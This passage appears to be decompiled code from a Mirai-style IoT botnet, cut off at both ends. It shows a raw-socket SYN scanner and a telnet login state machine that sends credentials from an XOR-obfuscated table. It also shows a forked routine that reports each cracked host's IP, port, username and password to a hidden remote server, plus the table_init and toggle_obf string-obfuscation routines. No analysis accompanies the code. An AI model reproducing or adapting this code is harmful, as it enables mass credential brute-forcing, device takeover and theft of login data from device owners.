        *(undefined2 *)(iVar19 + 0x17f2c) = 0;
        uVar15 = htons(0x14);
        uVar16 = checksum_tcpudp(pvVar45,iVar19 + 0x17f1c,uVar15,0x14);
        *(undefined2 *)(iVar19 + 0x17f2c) = uVar16;
        local_614.sa_data._2_4_ = *(undefined4 *)(iVar19 + 0x17f18);
        local_614.sa_data._0_2_ = *(undefined2 *)(iVar19 + 0x17f1e);
        local_614.sa_family = 2;
        sendto(*piVar49,pvVar45,0x28,0x4000,&local_614,0x10);
        local_6c0 = local_6c0 + 1;
        local_770 = iVar48;
      } while (local_6c0 < 0x180);
    }
    piVar24 = __errno_location();
    iVar48 = 0;
    puVar43 = (undefined4 *)(DAT_000173c8 + 0x16f00);
    while( true ) {
      do {
        do {
          *piVar24 = 0;
          sVar25 = recvfrom(*piVar49,&local_614,0x5ea,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
          uVar15 = local_600;
          if ((sVar25 < 1) || (*piVar24 == 0xb)) goto LAB_000170bc;
        } while (((sVar25 < 0x28) ||
                 (((local_604 != *piVar40 || (local_614.sa_data[7] != '\x06')) ||
                  (uVar17 = htons(0x17), uVar15 != uVar17)))) ||
                (((local_5fe != __netshort || ((local_5f3 & 0x12) != 0x12)) ||
                 ((local_5f3 & 5) != 0))));
        uVar26 = ntohl(local_5f8);
        uVar26 = htonl(uVar26 - 1);
      } while (uVar26 != local_614.sa_data._10_4_);
      if (0xff < iVar48) break;
      iVar19 = iVar48 * 0x120 + *piVar41;
      while (*(int *)(iVar19 + 0xc) != 0) {
        iVar48 = iVar48 + 1;
        iVar19 = iVar19 + 0x120;
        if (iVar48 == 0x100) goto LAB_000170bc;
      }
      *(undefined4 *)(iVar19 + 0x10) = local_614.sa_data._10_4_;
      *(uint16_t *)(iVar19 + 0x14) = local_600;
      local_694[0].sa_family = 0;
      local_694[0].sa_data[0] = '\0';
      local_694[0].sa_data[1] = '\0';
      local_694[0].sa_data[2] = '\0';
      local_694[0].sa_data[3] = '\0';
      local_694[0].sa_data[4] = '\0';
      local_694[0].sa_data[5] = '\0';
      local_694[0].sa_data[6] = '\0';
      local_694[0].sa_data[7] = '\0';
      local_694[0].sa_data[8] = '\0';
      local_694[0].sa_data[9] = '\0';
      local_694[0].sa_data[10] = '\0';
      local_694[0].sa_data[0xb] = '\0';
      local_694[0].sa_data[0xc] = '\0';
      local_694[0].sa_data[0xd] = '\0';
      if (*(int *)(iVar19 + 4) != -1) {
        close(*(int *)(iVar19 + 4));
      }
      iVar50 = socket(2,1,0);
      *(int *)(iVar19 + 4) = iVar50;
      if (iVar50 != -1) {
        *(undefined4 *)(iVar19 + 0x18) = 0;
        util_zero(iVar19 + 0x1c,0x100);
        iVar50 = *(int *)(iVar19 + 4);
        uVar23 = fcntl(iVar50,3,0);
        fcntl(iVar50,4,uVar23 | 0x800);
        local_694[0].sa_data._2_4_ = *(undefined4 *)(iVar19 + 0x10);
        local_694[0].sa_data._0_2_ = *(undefined2 *)(iVar19 + 0x14);
        local_694[0].sa_family = 2;
        *(undefined4 *)(iVar19 + 8) = *puVar43;
        *(undefined4 *)(iVar19 + 0xc) = 1;
        connect(*(int *)(iVar19 + 4),local_694,0x10);
      }
    }
LAB_000170bc:
    uVar23 = 0;
    memset(local_694,0,0x80);
    memset(&local_614,0,0x80);
    uVar53 = 0;
    piVar36 = (int *)(DAT_000173cc + 0x170f4);
    piVar44 = (int *)(DAT_000173d0 + 0x17100);
    local_6c0 = 0;
    do {
      iVar48 = local_6c0 * 0x120 + *piVar41;
      if (*(uint *)(iVar48 + 0xc) < 2) {
        if (*(uint *)(iVar48 + 0xc) != 0) {
          uVar27 = *(uint *)(iVar48 + 4);
          if (5 < (uint)(*piVar44 - *(int *)(iVar48 + 8))) goto LAB_00017140;
          iVar48 = (uVar27 >> 5) * 4;
          if ((int)uVar53 < (int)uVar27) {
            uVar53 = uVar27;
          }
          *(uint *)(local_614.sa_data + iVar48 + -2) =
               *(uint *)(local_614.sa_data + iVar48 + -2) | 1 << (uVar27 & 0x1f);
        }
      }
      else {
        uVar27 = *(uint *)(iVar48 + 4);
        if ((uint)(*piVar36 - *(int *)(iVar48 + 8)) < 0x1f) {
          iVar48 = (uVar27 >> 5) * 4;
          if ((int)uVar23 < (int)uVar27) {
            uVar23 = uVar27;
          }
          *(uint *)(local_694[0].sa_data + iVar48 + -2) =
               *(uint *)(local_694[0].sa_data + iVar48 + -2) | 1 << (uVar27 & 0x1f);
        }
        else {
LAB_00017140:
          close(uVar27);
          *(undefined4 *)(iVar48 + 4) = 0xffffffff;
          if ((*(uint *)(iVar48 + 0xc) < 3) ||
             (cVar37 = *(char *)(iVar48 + 0x11c) + '\x01', *(char *)(iVar48 + 0x11c) = cVar37,
             cVar37 == '\n')) {
            *(undefined1 *)(iVar48 + 0x11c) = 0;
            *(undefined4 *)(iVar48 + 0xc) = 0;
          }
          else {
            setup_connection_constprop_0(iVar48);
          }
        }
      }
      iVar48 = DAT_000173d8;
      local_6c0 = local_6c0 + 1;
    } while (local_6c0 < 0x100);
    if ((int)uVar23 < (int)uVar53) {
      uVar23 = uVar53;
    }
    puVar43 = (undefined4 *)(DAT_000173d4 + 0x171b0);
    local_6bc[3] = 0;
    local_6bc[4] = 0;
    local_6bc[1] = 1;
    local_6bc[2] = 0;
    psVar64 = (size_t *)(DAT_000173d8 + 0x171e8);
    __select_time64(uVar23 + 1,local_694,&local_614,0,local_6bc + 1);
    uVar20 = __time64(0);
    *(undefined4 *)(DAT_000173dc + 0x1720c) = uVar20;
    local_6c0 = 0;
    do {
      iVar19 = local_6c0 * 0x120;
      iVar50 = *piVar41;
      piVar36 = (int *)(iVar50 + iVar19);
      uVar23 = piVar36[1];
      if (uVar23 != 0xffffffff) {
        uVar53 = uVar23 & 0x1f;
        iVar61 = (uVar23 >> 5) * 4;
        if ((*(uint *)(local_614.sa_data + iVar61 + -2) >> uVar53 & 1) == 0) {
LAB_0001726c:
          if (((*(uint *)(local_694[0].sa_data + iVar61 + -2) >> uVar53 & 1) != 0) &&
             (piVar36[3] != 0)) {
            iVar19 = piVar36[6];
            piVar44 = piVar36 + 7;
joined_r0x00018158:
            if (iVar19 == 0x100) {
              memmove(piVar44,piVar36 + 0x17,0xc0);
              piVar36[6] = 0xc0;
            }
            *piVar24 = 0;
            pcVar47 = (char *)((int)piVar44 + piVar36[6]);
            sVar25 = recv(piVar36[1],pcVar47,0x100 - piVar36[6],0x4000);
            if (0 < sVar25) {
              pcVar47 = pcVar47 + -1;
              pcVar28 = pcVar47 + sVar25;
              do {
                pcVar47 = pcVar47 + 1;
                if (*pcVar47 == '\0') {
                  *pcVar47 = 'A';
                }
              } while (pcVar28 != pcVar47);
LAB_000181a8:
              iVar19 = piVar36[3];
              piVar36[2] = *(int *)(DAT_000173f4 + 0x181b8);
              iVar50 = DAT_000173f8;
              piVar36[6] = piVar36[6] + sVar25;
              pvVar45 = (void *)(DAT_000173fc + 0x181e4);
LAB_000181e4:
              iVar61 = iVar19;
              switch(iVar19) {
              case 2:
                iVar46 = piVar36[6];
                if (iVar46 < 1) goto LAB_000182b8;
                iVar51 = 0;
                __buf = piVar44;
                do {
                  if (((char)*__buf != -1) ||
                     (piVar33 = (int *)((int)piVar44 + iVar46), piVar33 <= (int *)((int)__buf + 1)))
                  {
LAB_000188f4:
                    if (iVar51 == 0) {
                      if ((iVar46 < 1) || ((char)piVar36[7] == -1)) goto LAB_000182ac;
LAB_00018914:
                      piVar36[3] = 3;
                      goto LAB_000187c4;
                    }
                    break;
                  }
                  cVar37 = *(char *)((int)__buf + 1);
                  piVar29 = (int *)((int)__buf + 2);
                  if (cVar37 == -1) {
                    iVar51 = iVar51 + 2;
                  }
                  else if (cVar37 == -3) {
                    local_6bc[0]._0_2_ = (short)*puVar43;
                    local_6a4._0_4_ = *psVar64;
                    local_6a4.sa_data._2_4_ = *(in_addr_t *)(iVar48 + 0x171ec);
                    local_6a4.sa_data[6] = (char)*(undefined4 *)(iVar48 + 0x171f0);
                    if (piVar33 <= piVar29) {
                      if (iVar51 == 0) {
                        if ((char)piVar36[7] != -1) {
                          iVar46 = piVar36[6];
                          goto LAB_00018914;
                        }
                        goto LAB_000182ac;
                      }
                      iVar46 = piVar36[6];
                      break;
                    }
                    cVar38 = *(char *)((int)__buf + 2);
                    if (cVar38 != '\x1f') {
                      if ((char)*__buf == -3) {
                        cVar37 = *(char *)((int)__buf + 1);
                        *(char *)__buf = -4;
                      }
                      else {
                        if ((char)*__buf == -5) {
                          *(char *)__buf = -3;
                        }
                        cVar37 = *(char *)((int)__buf + 1);
                      }
                      if (cVar37 != -3) goto LAB_00018644;
                      *(char *)((int)__buf + 1) = -4;
                      goto joined_r0x00018870;
                    }
                    send(piVar36[1],local_6bc,3,0x4000);
                    piVar29 = (int *)((int)__buf + 3);
                    send(piVar36[1],&local_6a4,9,0x4000);
                    iVar46 = piVar36[6];
                    iVar51 = iVar51 + 3;
                  }
                  else {
                    if (piVar33 <= piVar29) goto LAB_000188f4;
                    cVar38 = *(char *)((int)__buf + 2);
LAB_00018644:
                    if (cVar37 == -5) {
                      *(char *)((int)__buf + 1) = -3;
                    }
joined_r0x00018870:
                    if (cVar38 == -3) {
                      *(char *)((int)__buf + 2) = -4;
                    }
                    else if (cVar38 == -5) {
                      *(char *)((int)__buf + 2) = -3;
                    }
                    send(piVar36[1],__buf,3,0x4000);
                    iVar51 = iVar51 + 3;
                    iVar46 = piVar36[6];
                    piVar29 = (int *)((int)__buf + 3);
                  }
                  __buf = piVar29;
                } while (iVar51 < iVar46);
                piVar36[3] = 3;
                break;
              case 3:
                iVar46 = piVar36[6];
LAB_000187c4:
                iVar51 = iVar46 + -1;
                if (0 < iVar51) {
                  pbVar34 = (byte *)((int)piVar36 + iVar46 + 0x1b);
                  do {
                    if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) {
                      iVar51 = iVar51 + 1;
                      goto LAB_00018804;
                    }
                    iVar51 = iVar51 + -1;
                    pbVar34 = pbVar34 + -1;
                  } while (iVar51 != 0);
                }
                table_unlock_val(0x1b);
                table_unlock_val(0x1c);
                uVar20 = table_retrieve_val(0x1b,0);
                uVar31 = table_retrieve_val(0x1c,0);
                iVar51 = util_memsearch(piVar44,piVar36[6],uVar20,4);
                if (iVar51 == -1) {
                  iVar51 = util_memsearch(piVar44,piVar36[6],uVar31,5);
                  if (iVar51 == -1) {
                    table_lock_val(0x1b);
                    table_lock_val(0x1c);
                    iVar61 = 3;
                    iVar19 = piVar36[3];
                    goto LAB_000182b8;
                  }
                  iVar51 = iVar51 + 5;
                }
                else {
                  iVar51 = iVar51 + 4;
                }
                table_lock_val(0x1b);
                table_lock_val(0x1c);
                if (iVar51 == -1) {
                  iVar61 = 3;
                  iVar19 = piVar36[3];
                  goto LAB_000182b8;
                }
                if (iVar51 < 1) {
                  iVar19 = 3;
LAB_000182a0:
                  if (iVar51 == 0) {
LAB_000182ac:
                    iVar61 = iVar19;
                    iVar19 = piVar36[3];
                    goto LAB_000182b8;
                  }
                  iVar46 = piVar36[6];
                }
                else {
LAB_00018804:
                  send(piVar36[1],*(void **)*piVar36,(uint)*(byte *)((undefined4 *)*piVar36 + 3),
                       0x4000);
                  send(piVar36[1],(void *)(DAT_0001942c + 0x18830),2,0x4000);
                  piVar36[3] = 4;
                  iVar46 = piVar36[6];
                }
                break;
              case 4:
                iVar51 = piVar36[6] + -1;
                if (0 < iVar51) {
                  pbVar34 = (byte *)((int)piVar36 + piVar36[6] + 0x1b);
                  do {
                    bVar39 = *pbVar34;
                    bVar32 = bVar39 & 0xfb;
                    bVar68 = 0x39 < bVar32;
                    if (bVar32 != 0x3a) {
                      bVar68 = bVar39 != 0x23;
                    }
                    if (!bVar68 || (bVar32 == 0x3a || bVar39 == 0x24)) {
                      iVar51 = iVar51 + 1;
                      goto LAB_00018460;
                    }
                    iVar51 = iVar51 + -1;
                    pbVar34 = pbVar34 + -1;
                  } while (iVar51 != 0);
                }
                table_unlock_val(0x1a);
                uVar20 = table_retrieve_val(0x1a,0);
                iVar46 = util_memsearch(piVar44,piVar36[6],uVar20,7);
                if (iVar46 == -1) {
                  table_lock_val(0x1a);
                  iVar19 = piVar36[3];
                }
                else {
                  iVar51 = iVar46 + 7;
                  table_lock_val(0x1a);
                  if (iVar46 != -8) {
                    if (0 < iVar51) {
LAB_00018460:
                      send(piVar36[1],*(void **)(*piVar36 + 4),(uint)*(byte *)(*piVar36 + 0xd),
                           0x4000);
                      send(piVar36[1],(void *)(DAT_0001941c + 0x1848c),2,0x4000);
                      piVar36[3] = 5;
                      iVar46 = piVar36[6];
                      break;
                    }
                    goto LAB_000182a0;
                  }
LAB_000188e4:
                  iVar19 = piVar36[3];
                }
LAB_000182b8:
                if (iVar61 == iVar19) goto switchD_000181ec_default;
                goto LAB_000181e4;
              case 5:
                iVar19 = piVar36[6];
                iVar51 = iVar19 + -1;
                if (iVar51 < 1) goto joined_r0x00018158;
                pbVar34 = (byte *)((int)piVar36 + iVar19 + 0x1b);
                while( true ) {
                  if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) break;
                  iVar51 = iVar51 + -1;
                  pbVar34 = pbVar34 + -1;
                  if (iVar51 == 0) goto joined_r0x00018158;
                }
                iVar51 = iVar51 + 1;
                table_unlock_val(5);
                pvVar21 = (void *)table_retrieve_val(5,&local_6a4);
                send(piVar36[1],pvVar21,local_6a4._0_4_,0x4000);
                send(piVar36[1],(void *)(DAT_00019428 + 0x187a4),2,0x4000);
                table_lock_val(5);
                piVar36[3] = 6;
                iVar46 = piVar36[6];
                break;
              case 6:
                iVar19 = piVar36[6];
                iVar51 = iVar19 + -1;
                if (iVar51 < 1) goto joined_r0x00018158;
                pbVar34 = (byte *)((int)piVar36 + iVar19 + 0x1b);
                while( true ) {
                  if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) break;
                  iVar51 = iVar51 + -1;
                  pbVar34 = pbVar34 + -1;
                  if (iVar51 == 0) goto joined_r0x00018158;
                }
                iVar51 = iVar51 + 1;
                table_unlock_val(6);
                pvVar21 = (void *)table_retrieve_val(6,&local_6a4);
                send(piVar36[1],pvVar21,local_6a4._0_4_,0x4000);
                send(piVar36[1],(void *)(DAT_00019420 + 0x18548),2,0x4000);
                table_lock_val(6);
                piVar36[3] = 7;
                iVar46 = piVar36[6];
                break;
              case 7:
                iVar19 = piVar36[6];
                iVar51 = iVar19 + -1;
                if (iVar51 < 1) goto joined_r0x00018158;
                pbVar34 = (byte *)((int)piVar36 + iVar19 + 0x1b);
                while( true ) {
                  if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) break;
                  iVar51 = iVar51 + -1;
                  pbVar34 = pbVar34 + -1;
                  if (iVar51 == 0) goto joined_r0x00018158;
                }
                iVar51 = iVar51 + 1;
                table_unlock_val(4);
                pvVar21 = (void *)table_retrieve_val(4,&local_6a4);
                send(piVar36[1],pvVar21,local_6a4._0_4_,0x4000);
                send(piVar36[1],(void *)(DAT_00019424 + 0x18708),2,0x4000);
                table_lock_val(4);
                piVar36[3] = 8;
                iVar46 = piVar36[6];
                break;
              case 8:
                iVar19 = piVar36[6];
                iVar51 = iVar19 + -1;
                if (iVar51 < 1) goto joined_r0x00018158;
                pbVar34 = (byte *)((int)piVar36 + iVar19 + 0x1b);
                while( true ) {
                  if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) break;
                  iVar51 = iVar51 + -1;
                  pbVar34 = pbVar34 + -1;
                  if (iVar51 == 0) goto joined_r0x00018158;
                }
                iVar51 = iVar51 + 1;
                table_unlock_val(7);
                pvVar21 = (void *)table_retrieve_val(7,&local_6a4);
                send(piVar36[1],pvVar21,local_6a4._0_4_,0x4000);
                send(piVar36[1],pvVar45,2,0x4000);
                table_lock_val(7);
                piVar36[3] = 9;
                iVar46 = piVar36[6];
                break;
              case 9:
                iVar19 = piVar36[6];
                iVar51 = iVar19 + -1;
                if (iVar51 < 1) goto joined_r0x00018158;
                pbVar34 = (byte *)((int)piVar36 + iVar19 + 0x1b);
                while( true ) {
                  if (((*pbVar34 & 0xfb) == 0x3a) || (*pbVar34 - 0x23 < 3)) break;
                  iVar51 = iVar51 + -1;
                  pbVar34 = pbVar34 + -1;
                  if (iVar51 == 0) goto joined_r0x00018158;
                }
                iVar51 = iVar51 + 1;
                table_unlock_val(8);
                pvVar21 = (void *)table_retrieve_val(8,&local_6a4);
                send(piVar36[1],pvVar21,local_6a4._0_4_,0x4000);
                send(piVar36[1],(void *)(iVar50 + 0x181d8),2,0x4000);
                table_lock_val(8);
                piVar36[3] = 10;
                iVar46 = piVar36[6];
                break;
              case 10:
                table_unlock_val(10);
                uVar20 = table_retrieve_val(10,&local_6a4);
                iVar51 = util_memsearch(piVar44,piVar36[6],uVar20,local_6a4._0_4_ - 1);
                if (iVar51 == -1) {
                  table_lock_val(10);
                  table_unlock_val(9);
                  uVar20 = table_retrieve_val(9,&local_6a4);
                  iVar51 = util_memsearch(piVar44,piVar36[6],uVar20,local_6a4._0_4_ - 1);
                  table_lock_val(9);
                  if (iVar51 == -1) goto LAB_000188e4;
                  if (iVar51 < 1) goto LAB_000182a0;
                  puVar35 = (undefined4 *)*piVar36;
                  local_6bc[0] = piVar36[4];
                  local_6c2 = (undefined2)piVar36[5];
                  _Var18 = fork();
                  if (_Var18 < 1 && _Var18 != -1) {
                    iVar48 = socket(2,1,0);
                    if (iVar48 != -1) {
                      table_unlock_val(2);
                      puVar30 = (undefined1 *)resolv_lookup(DAT_00019430 + 0x18a54);
                      local_6a4.sa_family = 2;
                      table_retrieve_val(2,0);
                      if (puVar30 == (undefined1 *)0x0) {
                        local_6a4.sa_data._2_4_ = inet_addr((char *)(DAT_00019434 + 0x18d58));
                      }
                      else {
                        iVar19 = *(int *)(puVar30 + 4);
                        uVar20 = rand_next();
                        __aeabi_uidivmod(uVar20,*puVar30);
                        local_6a4.sa_data._2_4_ = *(in_addr_t *)(iVar19 + extraout_r1_00 * 4);
                        resolv_entries_free(puVar30);
                      }
                      table_lock_val(2);
                      iVar19 = connect(iVar48,&local_6a4,0x10);
                      if (iVar19 != -1) {
                        send(iVar48,&local_6c3,1,0x4000);
                        send(iVar48,local_6bc,4,0x4000);
                        send(iVar48,&local_6c2,2,0x4000);
                        send(iVar48,puVar35 + 3,1,0x4000);
                        send(iVar48,(void *)*puVar35,(uint)*(byte *)(puVar35 + 3),0x4000);
                        send(iVar48,(void *)((int)puVar35 + 0xd),1,0x4000);
                        send(iVar48,(void *)puVar35[1],(uint)*(byte *)((int)puVar35 + 0xd),0x4000);
                        close(iVar48);
                        exit(0);
                      }
                      close(iVar48);
                    }
                    exit(0);
                  }
                  close(piVar36[1]);
                  piVar36[1] = -1;
                  piVar36[3] = 0;
                  iVar46 = piVar36[6];
                }
                else {
                  table_lock_val(10);
                  close(piVar36[1]);
                  iVar51 = -1;
                  piVar36[1] = -1;
                  cVar37 = (char)piVar36[0x47] + '\x01';
                  *(char *)(piVar36 + 0x47) = cVar37;
                  if (cVar37 == '\n') {
                    *(undefined1 *)(piVar36 + 0x47) = 0;
                    piVar36[3] = 0;
                    iVar46 = piVar36[6];
                  }
                  else {
                    setup_connection_constprop_0(piVar36);
                    iVar46 = piVar36[6];
                  }
                }
                break;
              default:
                goto switchD_000181ec_default;
              }
              iVar19 = iVar46;
              if (iVar51 <= iVar46) {
                iVar19 = iVar51;
              }
              piVar36[6] = iVar46 - iVar19;
              memmove(piVar44,(char *)((int)piVar44 + iVar19),iVar46 - iVar19);
              iVar19 = piVar36[3];
              goto LAB_000181e4;
            }
            if (sVar25 == 0) {
              *piVar24 = 0x68;
            }
            else {
              if (sVar25 != -1) goto LAB_000181a8;
              if (*piVar24 == 0xb) goto LAB_00017288;
            }
            close(piVar36[1]);
            bVar39 = (char)piVar36[0x47] + 1;
            *(byte *)(piVar36 + 0x47) = bVar39;
            piVar36[1] = -1;
            if (bVar39 < 10) {
              setup_connection_constprop_0(piVar36);
            }
            else {
              *(undefined1 *)(piVar36 + 0x47) = 0;
              piVar36[3] = 0;
            }
          }
          goto LAB_00017288;
        }
        local_6a4.sa_family = 4;
        local_6a4.sa_data[0] = '\0';
        local_6a4.sa_data[1] = '\0';
        local_6bc[0] = 0;
        iVar61 = getsockopt(uVar23,1,4,local_6bc,(socklen_t *)&local_6a4);
        if (iVar61 == 0 && local_6bc[0] == 0) {
          piVar36[3] = 2;
          uVar20 = rand_next();
          __aeabi_uidivmod(uVar20,*(undefined2 *)(DAT_000173e8 + 0x180bc));
          if (*(int *)(DAT_000173ec + 0x180d0) < 1) {
            iVar61 = 0;
          }
          else {
            iVar61 = *(int *)(DAT_000173f0 + 0x180e0);
            iVar51 = 0;
            do {
              if (((uint)*(ushort *)(iVar61 + 8) <= (extraout_r1 & 0xffff)) &&
                 ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar61 + 10))) goto LAB_00018110;
              iVar51 = iVar51 + 1;
              iVar61 = iVar61 + 0x10;
            } while (iVar51 != *(int *)(DAT_000173ec + 0x180d0));
            iVar61 = 0;
          }
LAB_00018110:
          uVar23 = piVar36[1];
          *(int *)(iVar50 + iVar19) = iVar61;
          piVar36[6] = 0;
          uVar53 = uVar23 & 0x1f;
          iVar61 = (uVar23 >> 5) << 2;
          goto LAB_0001726c;
        }
        close(piVar36[1]);
        *(undefined1 *)(piVar36 + 0x47) = 0;
        piVar36[1] = -1;
        piVar36[3] = 0;
      }
LAB_00017288:
      local_6c0 = local_6c0 + 1;
    } while (local_6c0 < 0x100);
  } while( true );
switchD_000181ec_default:
  if (iVar19 == 0) goto LAB_00017288;
  iVar19 = piVar36[6];
  goto joined_r0x00018158;
}

// ---- toggle_obf @ 00019d54 ----

void toggle_obf(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  
  uVar4 = *(undefined4 *)(DAT_00019dec + 0x19d64);
  iVar1 = *(int *)(DAT_00019df0 + 0x19d6c + DAT_00019df4);
  iVar5 = iVar1 + param_1 * 8;
  if (*(short *)(iVar5 + 4) == 0) {
    return;
  }
  iVar2 = 0;
  do {
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)uVar4;
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 8);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x10);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x18);
    iVar2 = iVar2 + 1;
  } while (iVar2 < (int)(uint)*(ushort *)(iVar5 + 4));
  return;
}

// ---- table_init @ 00019df8 ----

void table_init(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  int iVar3;
  int iVar4;
  
  iVar1 = DAT_0001a2cc;
  uVar2 = malloc(2);
  util_memcpy(uVar2,DAT_0001a2d0 + 0x19e24,2);
  iVar4 = DAT_0001a2d4;
  iVar3 = *(int *)(iVar1 + 0x19e28 + DAT_0001a2d4);
  *(undefined4 *)(iVar3 + 8) = uVar2;
  *(undefined2 *)(iVar3 + 0xc) = 2;
  uVar2 = malloc(2,extraout_r1,iVar4,iVar1 + 0x19e28);
  iVar1 = DAT_0001a2dc;
  iVar4 = DAT_0001a2dc + 0x19e70;
  util_memcpy(uVar2,DAT_0001a2d8 + 0x19e68,2);
  *(undefined4 *)(iVar3 + 0x10) = uVar2;
  *(undefined2 *)(iVar3 + 0x14) = 2;
  uVar2 = malloc(0x11);
  util_memcpy(uVar2,iVar4,0x11);
  *(undefined4 *)(iVar3 + 0x18) = uVar2;
  *(undefined2 *)(iVar3 + 0x1c) = 0x11;
  uVar2 = malloc(6);
  util_memcpy(uVar2,DAT_0001a2e0 + 0x19eb4,6);
  *(undefined4 *)(iVar3 + 0x20) = uVar2;
  *(undefined2 *)(iVar3 + 0x24) = 6;
  uVar2 = malloc(7);
  util_memcpy(uVar2,DAT_0001a2e4 + 0x19ee4,7);
  *(undefined4 *)(iVar3 + 0x28) = uVar2;
  *(undefined2 *)(iVar3 + 0x2c) = 7;
  uVar2 = malloc(7);
  util_memcpy(uVar2,DAT_0001a2e8 + 0x19f0c,7);
  *(undefined4 *)(iVar3 + 0x30) = uVar2;
  *(undefined2 *)(iVar3 + 0x34) = 7;
  uVar2 = malloc(3);
  util_memcpy(uVar2,DAT_0001a2ec + 0x19f30,3);
  *(undefined4 *)(iVar3 + 0x38) = uVar2;
  *(undefined2 *)(iVar3 + 0x3c) = 3;
  uVar2 = malloc(0x12);
  util_memcpy(uVar2,DAT_0001a2f0 + 0x19f58,0x12);
  *(undefined4 *)(iVar3 + 0x40) = uVar2;
  *(undefined2 *)(iVar3 + 0x44) = 0x12;
  uVar2 = malloc(0x17);
  util_memcpy(uVar2,DAT_0001a2f4 + 0x19f80,0x17);
  *(undefined4 *)(iVar3 + 0x48) = uVar2;
  *(undefined2 *)(iVar3 + 0x4c) = 0x17;
  uVar2 = malloc(9);
  util_memcpy(uVar2,DAT_0001a2f8 + 0x19fa8,9);
  *(undefined4 *)(iVar3 + 0x50) = uVar2;
  *(undefined2 *)(iVar3 + 0x54) = 9;
  uVar2 = malloc(0x10);
  util_memcpy(uVar2,DAT_0001a2fc + 0x19fd0,0x10);
  *(undefined4 *)(iVar3 + 0x58) = uVar2;
  *(undefined2 *)(iVar3 + 0x5c) = 0x10;
  uVar2 = malloc(0x16);
  util_memcpy(uVar2,DAT_0001a300 + 0x19ff4,0x16);
  *(undefined4 *)(iVar3 + 0x60) = uVar2;
  *(undefined2 *)(iVar3 + 100) = 0x16;
  uVar2 = malloc(7);
  util_memcpy(uVar2,DAT_0001a304 + 0x1a01c,7);
  *(undefined4 *)(iVar3 + 0x68) = uVar2;
  *(undefined2 *)(iVar3 + 0x6c) = 7;
  uVar2 = malloc(5);
  util_memcpy(uVar2,DAT_0001a308 + 0x1a040,5);
  *(undefined4 *)(iVar3 + 0x70) = uVar2;
  *(undefined2 *)(iVar3 + 0x74) = 5;
  uVar2 = malloc(4);
  util_memcpy(uVar2,DAT_0001a30c + 0x1a064,4);
  *(undefined4 *)(iVar3 + 0x78) = uVar2;
  *(undefined2 *)(iVar3 + 0x7c) = 4;
  uVar2 = malloc(6);
  util_memcpy(uVar2,DAT_0001a310 + 0x1a08c,6);
  *(undefined4 *)(iVar3 + 0x80) = uVar2;
  *(undefined2 *)(iVar3 + 0x84) = 6;
  uVar2 = malloc(0xe);
  util_memcpy(uVar2,DAT_0001a314 + 0x1a0b0,0xe);
  *(undefined4 *)(iVar3 + 0x88) = uVar2;
  *(undefined2 *)(iVar3 + 0x8c) = 0xe;
  uVar2 = malloc(8);
  util_memcpy(uVar2,DAT_0001a318 + 0x1a0d4,8);
  *(undefined4 *)(iVar3 + 0xf0) = uVar2;
  *(undefined2 *)(iVar3 + 0xf4) = 8;
  uVar2 = malloc(7);
  util_memcpy(uVar2,DAT_0001a31c + 0x1a0fc,7);
  *(undefined4 *)(iVar3 + 0xf8) = uVar2;
  *(undefined2 *)(iVar3 + 0xfc) = 7;
  uVar2 = malloc(0x10);
  util_memcpy(uVar2,DAT_0001a320 + 0x1a124,0x10);
  *(undefined4 *)(iVar3 + 0x90) = uVar2;
  iVar4 = DAT_0001a324;
  *(undefined2 *)(iVar3 + 0x94) = 0x10;
  uVar2 = malloc(8);
  util_memcpy(uVar2,iVar4 + 0x1a13c,8);
  *(undefined4 *)(iVar3 + 0x98) = uVar2;
  *(undefined2 *)(iVar3 + 0x9c) = 8;
  uVar2 = malloc(0x15);
  util_memcpy(uVar2,iVar1 + 0x19e84,0x15);
  *(undefined4 *)(iVar3 + 0xa0) = uVar2;
  *(undefined2 *)(iVar3 + 0xa4) = 0x15;
  uVar2 = malloc(0x15);
  util_memcpy(uVar2,iVar1 + 0x19e84,0x15);
  *(undefined4 *)(iVar3 + 0xa8) = uVar2;
  *(undefined2 *)(iVar3 + 0xac) = 0x15;
  uVar2 = malloc(0x11);
  util_memcpy(uVar2,DAT_0001a328 + 0x1a1b8,0x11);
  *(undefined2 *)(iVar3 + 0xb4) = 0x11;
  *(undefined4 *)(iVar3 + 0xb0) = uVar2;
  uVar2 = malloc(0xc);
  util_memcpy(uVar2,DAT_0001a32c + 0x1a1dc,0xc);
  *(undefined4 *)(iVar3 + 0xb8) = uVar2;
  *(undefined2 *)(iVar3 + 0xbc) = 0xc;
  uVar2 = malloc(0xe);
  util_memcpy(uVar2,DAT_0001a330 + 0x1a204,0xe);
  *(undefined2 *)(iVar3 + 0xc4) = 0xe;
  *(undefined4 *)(iVar3 + 0xc0) = uVar2;
  uVar2 = malloc(0x13);
  util_memcpy(uVar2,DAT_0001a334 + 0x1a228,0x13);
  *(undefined2 *)(iVar3 + 0xcc) = 0x13;
  *(undefined4 *)(iVar3 + 200) = uVar2;
  uVar2 = malloc(8);
  util_memcpy(uVar2,iVar4 + 0x1a13c,8);
  *(undefined4 *)(iVar3 + 0xd0) = uVar2;
  *(undefined2 *)(iVar3 + 0xd4) = 8;
  uVar2 = malloc(5);
  util_memcpy(uVar2,DAT_0001a338 + 0x1a270,5);
  *(undefined4 *)(iVar3 + 0xd8) = uVar2;
  *(undefined2 *)(iVar3 + 0xdc) = 5;
  uVar2 = malloc(6);
